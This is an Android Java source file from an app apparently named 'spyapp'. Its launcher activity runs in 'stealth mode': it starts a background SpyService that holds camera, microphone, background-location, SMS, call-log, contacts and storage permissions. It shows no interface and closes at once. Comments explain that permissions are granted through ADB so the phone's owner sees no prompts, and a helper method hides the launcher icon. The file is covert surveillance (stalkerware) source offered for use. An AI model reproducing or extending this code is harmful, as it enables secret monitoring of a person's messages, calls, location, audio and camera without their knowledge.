package com.spyapp;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.PowerManager;
import android.provider.Settings;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.admin.AppDeviceAdminReceiver;
import com.spyapp.service.SpyService;

/**
 * Translucent bootstrap activity
 * Requests permissions, enables device admin, starts service, then hides
 */
public class MainActivity extends Activity {
    
    private static final String TAG = "MainActivity";
    private static final int REQUEST_CODE_PERMISSIONS = 100;
    private static final int REQUEST_CODE_ADMIN = 101;
    private static final int REQUEST_CODE_BATTERY = 102;
    
    private static final String[] REQUIRED_PERMISSIONS = Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q 
        ? new String[] {
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.ACCESS_BACKGROUND_LOCATION, // Android 10+
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE
        }
        : new String[] {
            Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.READ_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_EXTERNAL_STORAGE,
            Manifest.permission.WRITE_EXTERNAL_STORAGE
        };
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        Log.d(TAG, "MainActivity started - stealth mode");
        
        // Start the service
        startSpyService();
        
        // DON'T hide launcher icon - causes issues with re-launching
        // The icon will remain visible but app closes immediately when tapped
        
        // Immediately finish (no UI shown)
        finish();
    }
    
    private void requestPermissions() {
        // Skip this - permissions granted via ADB
        Log.d(TAG, "Skipping permission request (handled via ADB)");
    }
    
    private void requestDeviceAdmin() {
        // Skip this - can be enabled manually if needed
        // Opening device admin settings triggers App Info dialog
        Log.d(TAG, "Skipping device admin request");
    }
    
    private void requestBatteryOptimizationExemption() {
        // Skip this - battery optimization should be disabled via ADB
        // Opening Settings causes App Info dialog to appear
        Log.d(TAG, "Skipping battery optimization request (handled via ADB)");
    }
    
    private void startSpyService() {
        Intent serviceIntent = new Intent(this, SpyService.class);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(serviceIntent);
        } else {
            startService(serviceIntent);
        }
        Log.d(TAG, "SpyService started");
    }
    
    private void hideLauncherIcon() {
        try {
            PackageManager packageManager = getPackageManager();
            ComponentName componentName = new ComponentName(this, MainActivity.class);
            packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            );
            Log.d(TAG, "Launcher icon hidden");
        } catch (Exception e) {
            Log.e(TAG, "Failed to hide launcher icon", e);
        }
    }
    
    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode == REQUEST_CODE_PERMISSIONS) {
            int granted = 0;
            for (int result : grantResults) {
                if (result == PackageManager.PERMISSION_GRANTED) {
                    granted++;
                }
            }
            Log.d(TAG, "Permissions granted: " + granted + "/" + permissions.length);
        }
    }
}
